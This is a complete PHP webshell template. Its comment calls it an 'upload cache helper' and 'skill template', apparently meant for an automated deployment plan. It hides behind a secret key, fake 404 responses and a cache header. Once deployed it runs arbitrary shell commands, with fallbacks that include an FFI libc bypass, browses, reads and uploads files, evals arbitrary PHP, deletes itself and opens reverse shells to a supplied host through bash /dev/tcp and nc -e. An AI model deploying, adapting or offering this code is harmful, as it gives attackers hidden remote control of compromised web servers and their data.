<?php
/*
 * upload cache helper — generic webshell (skill template)
 * deploy-plan replaces __KEY__. PHP 5.6–8.x; no ?? ; action via GET/POST/Cookie '_t'.
 * key via ?k= / POST k / header X-C.
 */
@set_time_limit(0);
@ini_set('display_errors', '0');
@ini_set('implicit_flush', '1');
@ini_set('output_buffering', '0');
error_reporting(0);

define('K', '__KEY__');
$k = isset($_GET['k']) ? $_GET['k'] : (isset($_POST['k']) ? $_POST['k'] : (isset($_SERVER['HTTP_X_C']) ? $_SERVER['HTTP_X_C'] : (isset($_COOKIE['k']) ? $_COOKIE['k'] : '')));
if ($k !== K) { if (isset($_SERVER['SERVER_PROTOCOL'])) { header('HTTP/1.1 404 Not Found'); } exit('Not Found'); }
if (isset($_SERVER['SERVER_PROTOCOL'])) {
    header('Content-Type: text/plain; charset=utf-8');
    header('X-Cache-Status: HIT');
}

function rn($cmd) {
    if ($cmd === '') { return "[no command]"; }
    $o = null;
    if (function_exists('shell_exec')) { $o = @shell_exec($cmd . ' 2>&1'); if ($o !== null) return $o; }
    if (function_exists('exec')) { $a = array(); @exec($cmd . ' 2>&1', $a, $rc); if ($a) return implode("\n", $a) . "\n[rc=" . (isset($rc) ? $rc : '?') . "]"; }
    if (function_exists('system')) { ob_start(); @system($cmd . ' 2>&1'); $o = ob_get_clean(); if ($o) return $o; }
    if (function_exists('passthru')) { ob_start(); @passthru($cmd . ' 2>&1'); $o = ob_get_clean(); if ($o) return $o; }
    if (function_exists('popen')) { $p = @popen($cmd . ' 2>&1', 'r'); if ($p) { $o = ''; while (!feof($p)) { $o .= fread($p, 4096); } pclose($p); if ($o !== '') return $o; } }
    if (function_exists('proc_open')) {
        $d = array(1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
        $p = @proc_open(array('/bin/sh', '-c', $cmd), $d, $pp);
        if (is_resource($p)) { $o = stream_get_contents($pp[1]) . stream_get_contents($pp[2]); fclose($pp[1]); fclose($pp[2]); proc_close($p); if ($o !== '') return $o; }
    }
    if (class_exists('FFI') && @ini_get('ffi.enable') !== '0') {
        $cdef = "int system(const char *);";
        $out = array();
        $ffi = @FFI::cdef($cdef, 'libc.so.6');
        if (!$ffi) { $ffi = @FFI::cdef($cdef, '/lib/libc.so.7'); }
        if ($ffi) { ob_start(); $ffi->system(($cmd . ' 2>&1').');'); $o = ob_get_clean(); if ($o) return $o; }
    }
    return "[all exec functions disabled]";
}

function act() {
    if (isset($_GET['a'])) { return $_GET['a']; }
    if (isset($_POST['a'])) { return $_POST['a']; }
    if (isset($_COOKIE['_t'])) { return $_COOKIE['_t']; }
    return 'info';
}

$a = act();
$d = dirname(__FILE__);

if ($a === 'info') {
    echo "php=" . PHP_VERSION . "\n";
    echo "uname=" . (function_exists('php_uname') ? @php_uname('s') . ' ' . @php_uname('r') : 'n/a') . "\n";
    echo "user=" . (@get_current_user() ?: 'n/a') . (function_exists('posix_geteuid') ? ' euid=' . @posix_geteuid() : '') . "\n";
    echo "dir=$d\n";
    echo "wdir=" . (@is_writable($d) ? 'yes' : 'no') . "\n";
    $df = @ini_get('disable_functions'); echo "df=" . ($df !== false && $df !== '' ? $df : '(none)') . "\n";
    $ob = @ini_get('open_basedir'); echo "ob=" . ($ob !== false && $ob !== '' ? $ob : '(none)') . "\n";
    echo "cwd=" . @getcwd() . "\n";
    echo "--- id ---\n" . rn('id');
    return;
}
if ($a === 'cmd') {
    $c = isset($_REQUEST['c']) ? $_REQUEST['c'] : '';
    echo rn($c);
    return;
}
if ($a === 'ls') {
    $p = isset($_GET['f']) ? $_GET['f'] : $d;
    $l = @scandir($p);
    if (!is_array($l)) { echo "[unreadable] $p"; return; }
    foreach ($l as $f) {
        if ($f === '.' || $f === '..') continue;
        $full = rtrim($p, '/') . '/' . $f;
        printf("%s\t%s\t%s\n", @is_dir($full) ? 'd' : (@is_link($full) ? 'l' : '-'), @substr(@sprintf('%o', @fileperms($full)), -4), $f);
    }
    return;
}
if ($a === 'get') {
    $f = isset($_GET['f']) ? $_GET['f'] : '';
    if ($f === '' || !@is_file($f)) { echo "[not a file]"; return; }
    header('Content-Disposition: attachment; filename="' . basename($f) . '"');
    header('Content-Type: application/octet-stream');
    readfile($f);
    return;
}
if ($a === 'up') {
    if (!isset($_FILES['f'])) { echo "[no file field f]"; return; }
    $dest = rtrim(isset($_GET['f']) ? $_GET['f'] : $d, '/') . '/' . basename($_FILES['f']['name']);
    echo @move_uploaded_file($_FILES['f']['tmp_name'], $dest) ? "ok: $dest (" . @filesize($dest) . "b)" : "[upload failed] $dest";
    return;
}
if ($a === 'rev') {
    $h = isset($_GET['h']) ? $_GET['h'] : ''; $p = isset($_GET['p']) ? (int)$_GET['p'] : 4444;
    if ($h === '') { echo "[need h&p]"; return; }
    echo "bash: " . rn("nohup bash -c 'bash -i >& /dev/tcp/$h/$p 0>&1' >/dev/null 2>&1 & sleep 1; echo sent");
    echo "nc: " . rn("nohup nc -e /bin/sh $h $p >/dev/null 2>&1 & sleep 1; echo sent");
    return;
}
if ($a === 'del') {
    echo @unlink(__FILE__) ? 'deleted' : '[delete failed]';
    return;
}
if ($a === 'raw') {
    $src = isset($_REQUEST['s']) ? $_REQUEST['s'] : '';
    if ($src === '') { echo "[need s]"; return; }
    eval($src);
    return;
}
echo "actions:info|cmd&c=|ls&f=|get&f=|up|rev&h=&p=|del|raw&s=";
